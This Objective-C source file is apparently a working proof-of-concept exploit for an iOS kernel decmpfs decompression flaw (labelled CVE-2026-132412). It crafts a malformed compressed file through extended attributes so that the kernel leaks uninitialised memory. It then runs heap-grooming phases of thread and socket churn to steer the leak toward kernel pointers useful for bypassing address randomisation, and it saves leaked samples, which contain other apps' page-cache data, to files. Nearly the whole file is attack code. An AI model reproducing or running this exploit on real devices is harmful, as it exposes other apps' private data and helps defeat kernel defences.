// ProbeDecmpfs.m
//
// CVE-2026-132412 — AppleFSCompressionTypeZlib is missing the per-chunk output
// size validation (fixed in iOS 27.2; this device is 27.0.1).
//
// The file is a decmpfs "type 10" (Stored) file backed by a ResourceFork with
// two chunks: chunk0 decompresses to 16 bytes (short), chunk1 to a full 64 KiB.
// did_read (65552) covers both assumed windows, so the zero fill only touches
// chunk1 and the unwritten tail of chunk0's 64 KiB output window — bytes the
// 128 KiB output buffer held before — is returned to userspace.
//
// v3: the leak works (64 samples of recycled pages: other apps' page-cache
// content).  Now we try to STEER which pages the 128 KiB output buffer gets:
//   p0  baseline
//   p1  thread churn (kernel stacks) + wait (stack_collect -> kmem_free)
//   p2  socket churn
//   p3  long run (512 loops)
// Any sample that shows a kernel-pointer-shaped qword is saved as leak_<phase>_<it>.bin.

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdint.h>
#import <pthread.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <sys/socket.h>
#import "ProbeLog.h"
#import "Probes.h"

#define DEC_CHUNK 65536u
#define DEC_SIZE  (2u * DEC_CHUNK)

static uint8_t g_rsrc[12 + 17 + 1 + DEC_CHUNK];
static uint8_t g_readbuf[DEC_SIZE];

static NSString *DecDocs(void) {
    NSArray *d = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return d.firstObject ?: NSTemporaryDirectory();
}

// Classify a leaked qword against the iOS 27 arm64 kernel VA layout we
// observed in the panic log:
//   0xfffffff0........  static text/data (KASLR-shifted)
//   0xffffffde........  heap: thread stacks, kalloc
//   0xfffffe00........  kernel map
static int DecPtrClass(uint64_t q) {
    if (q >= 0xfffffff000000000ULL && q < 0xfffffff200000000ULL) return 1;
    if (q >= 0xffffffde00000000ULL && q < 0xfffffff000000000ULL) return 2;
    if (q >= 0xfffffe0000000000ULL && q < 0xffffffe000000000ULL) return 3;
    return 0;
}

static pthread_mutex_t g_save_lock = PTHREAD_MUTEX_INITIALIZER;

typedef struct {
    const char *phase;
    uint64_t  kern_total;
    int       saved;
    int       best_i;
    uint64_t  best_nz;
    uint64_t  first_s, first_h, first_k;
} DecStats;

// One "phase": run nloops decode iterations on the mapped file and report.
static void DecRounds(const char *phase, uint8_t *m, int nloops,
                      NSString *docs, DecStats *st) {
    for (int it = 0; it < nloops; it++) {
        madvise(m, DEC_SIZE, MADV_WILLNEED);
        volatile uint8_t touch = m[DEC_CHUNK];
        (void)touch;

        const uint8_t *leak = m + 16;       // chunk0 wrote 16 bytes only
        size_t n = DEC_CHUNK - 16;
        uint64_t nz = 0, cs = 0, ch = 0, ck = 0;
        for (size_t k = 0; k < n; k++) if (leak[k]) nz++;
        for (size_t k = 0; k + 8 <= n; k += 8) {
            uint64_t q; memcpy(&q, leak + k, 8);
            int c = DecPtrClass(q);
            if (c == 1) { cs++; if (!st->first_s) st->first_s = q; }
            else if (c == 2) { ch++; if (!st->first_h) st->first_h = q; }
            else if (c == 3) { ck++; if (!st->first_k) st->first_k = q; }
        }

        int sanity_aa = (m[0] == 0xAA && m[1] == 0xAA && m[15] == 0xAA);
        int sanity_bb = (m[DEC_CHUNK + 1] == 0xBB);
        int own_fill = (leak[0] == 0xBB && leak[1] == 0xBB && leak[2] == 0xBB && leak[3] == 0xBB);

        [[ProbeLog shared] log:@"decmpfs: %s it=%d nz=%llu s=%llu h=%llu km=%llu aa=%d bb=%d head=%08x",
            phase, it, (unsigned long long)nz, (unsigned long long)cs, (unsigned long long)ch,
            (unsigned long long)ck, sanity_aa, sanity_bb,
            (unsigned)(leak[0] | leak[1]<<8 | leak[2]<<16 | leak[3]<<24)];

        if ((int)nz > (int)st->best_nz) { st->best_nz = nz; st->best_i = it; }

        int interesting = (cs + ch + ck) > 0;
        if ((!own_fill && nz > 256 && st->saved < 10) || (interesting && st->saved < 20)) {
            NSString *fn = [NSString stringWithFormat:@"leak_%s_%02d.bin", phase, it];
            NSData *d = [NSData dataWithBytes:leak length:n];
            if ([d writeToFile:[docs stringByAppendingPathComponent:fn] atomically:YES]) st->saved++;
        }
        st->kern_total += cs + ch + ck;

        msync(m, DEC_SIZE, MS_INVALIDATE);   // evict; next loop decodes again
    }
}

static void *DecThreadFn(void *arg) {
    (void)arg;
    for (int i = 0; i < 8; i++) {
        volatile int x = getpid();
        (void)x;
        usleep(1000);
    }
    return NULL;
}

void ProbeDecmpfs(void) {
    NSString *docs = DecDocs();
    NSString *path = [docs stringByAppendingPathComponent:@"decmpfs_leak.bin"];
    const char *p = path.fileSystemRepresentation;

    [[ProbeLog shared] log:@"decmpfs: start path=%@", path];

    // ---- build the malformed compressed file --------------------------------
    // header: magic "cmpf" LE, type 10, uncompressed_size 131072
    uint8_t hdr[16] = { 'f','p','m','c', 10,0,0,0, 0x00,0x00,0x02,0x00, 0,0,0,0 };

    uint32_t table[3] = { 12, 12 + 17, (uint32_t)sizeof(g_rsrc) };
    memcpy(g_rsrc, table, sizeof(table));
    g_rsrc[12] = 0xCC; memset(g_rsrc + 13, 0xAA, 16);
    g_rsrc[29] = 0xCC; memset(g_rsrc + 30, 0xBB, DEC_CHUNK);
    [[ProbeLog shared] log:@"decmpfs: rsrc size=%zu table={12,29,%zu}",
        sizeof(g_rsrc), sizeof(g_rsrc)];

    unlink(p);
    int fd = open(p, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) {
        [[ProbeLog shared] log:@"decmpfs: open fail errno=%d(%s)", errno, strerror(errno)];
        return;
    }

    errno = 0;
    int r1 = fsetxattr(fd, "com.apple.decmpfs", hdr, sizeof(hdr), 0, 0);
    int e1 = errno;
    [[ProbeLog shared] log:@"decmpfs: fsetxattr(decmpfs) -> %d errno=%d(%s)", r1, e1, strerror(e1)];

    errno = 0;
    int r2 = fsetxattr(fd, "com.apple.ResourceFork", g_rsrc, sizeof(g_rsrc), 0, 0);
    int e2 = errno;
    [[ProbeLog shared] log:@"decmpfs: fsetxattr(ResourceFork) -> %d errno=%d(%s)", r2, e2, strerror(e2)];

    errno = 0;
    int r3 = fchflags(fd, 0x20); /* UF_COMPRESSED */
    int e3 = errno;
    [[ProbeLog shared] log:@"decmpfs: fchflags(UF_COMPRESSED) -> %d errno=%d(%s)", r3, e3, strerror(e3)];

    if (r1 != 0 || r2 != 0 || r3 != 0) {
        [[ProbeLog shared] log:@"decmpfs: SETUP FAILED (xattr/flags not permitted) — stop"];
        close(fd);
        return;
    }
    close(fd);

    // ---- read() probe (patched systems return 0 / EINVAL) -------------------
    fd = open(p, O_RDONLY);
    if (fd < 0) { [[ProbeLog shared] log:@"decmpfs: reopen fail errno=%d", errno]; return; }
    errno = 0;
    ssize_t rn = read(fd, g_readbuf, sizeof(g_readbuf));
    int re = errno;
    [[ProbeLog shared] log:@"decmpfs: read(%u) -> %zd errno=%d(%s)%s",
        DEC_SIZE, rn, re, strerror(re), (rn <= 0) ? "  PATCHED-or-rejected" : "  DECODER-ACCEPTED"];
    if (rn <= 0) {
        close(fd);
        [[ProbeLog shared] log:@"decmpfs: done (no leak on this build)"];
        return;
    }

    // ---- mmap + repeated leak ------------------------------------------------
    uint8_t *m = mmap(NULL, DEC_SIZE, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) {
        [[ProbeLog shared] log:@"decmpfs: mmap fail errno=%d", errno];
        close(fd);
        return;
    }

    DecStats st;
    memset(&st, 0, sizeof st);
    st.best_i = -1;

    // p0: baseline 64 loops
    DecRounds("p0", m, 64, docs, &st);
    [[ProbeLog shared] log:@"decmpfs: phase p0 done kern=%llu saved=%d best_nz=%llu",
        (unsigned long long)st.kern_total, st.saved, (unsigned long long)st.best_nz];
    st.kern_total = 0; st.saved = 0; st.best_nz = 0; st.best_i = -1;

    // p1: thread churn — kernel stacks, then wait for stack_collect to kmem_free
    {
        pthread_t th[48];
        int made = 0;
        for (int i = 0; i < 48; i++) {
            if (pthread_create(&th[i], NULL, DecThreadFn, NULL) == 0) made++;
        }
        for (int i = 0; i < made; i++) pthread_join(th[i], NULL);
        [[ProbeLog shared] log:@"decmpfs: p1 spawned+joined %d threads, sleeping 4s for stack_collect", made];
        sleep(4);
        DecRounds("p1", m, 64, docs, &st);
        [[ProbeLog shared] log:@"decmpfs: phase p1 done kern=%llu saved=%d best_nz=%llu",
            (unsigned long long)st.kern_total, st.saved, (unsigned long long)st.best_nz];
        st.kern_total = 0; st.saved = 0; st.best_nz = 0; st.best_i = -1;
    }

    // p2: socket churn — open 256 UDP sockets then close them
    {
        int sv[256];
        int made = 0;
        for (int i = 0; i < 256; i++) {
            sv[i] = socket(AF_INET, SOCK_DGRAM, 0);
            if (sv[i] >= 0) made++;
        }
        for (int i = 0; i < 256; i++) if (sv[i] >= 0) close(sv[i]);
        [[ProbeLog shared] log:@"decmpfs: p2 made+closed %d sockets", made];
        DecRounds("p2", m, 64, docs, &st);
        [[ProbeLog shared] log:@"decmpfs: phase p2 done kern=%llu saved=%d best_nz=%llu",
            (unsigned long long)st.kern_total, st.saved, (unsigned long long)st.best_nz];
        st.kern_total = 0; st.saved = 0; st.best_nz = 0; st.best_i = -1;
    }

    // p3: long run 512 loops
    DecRounds("p3", m, 512, docs, &st);
    [[ProbeLog shared] log:@"decmpfs: phase p3 done kern=%llu saved=%d best_nz=%llu",
        (unsigned long long)st.kern_total, st.saved, (unsigned long long)st.best_nz];

    [[ProbeLog shared] log:@"decmpfs: summary first_s=0x%016llx first_h=0x%016llx first_k=0x%016llx",
        (unsigned long long)st.first_s, (unsigned long long)st.first_h, (unsigned long long)st.first_k];

    munmap(m, DEC_SIZE);
    close(fd);
    [[ProbeLog shared] log:@"decmpfs: done"];
}
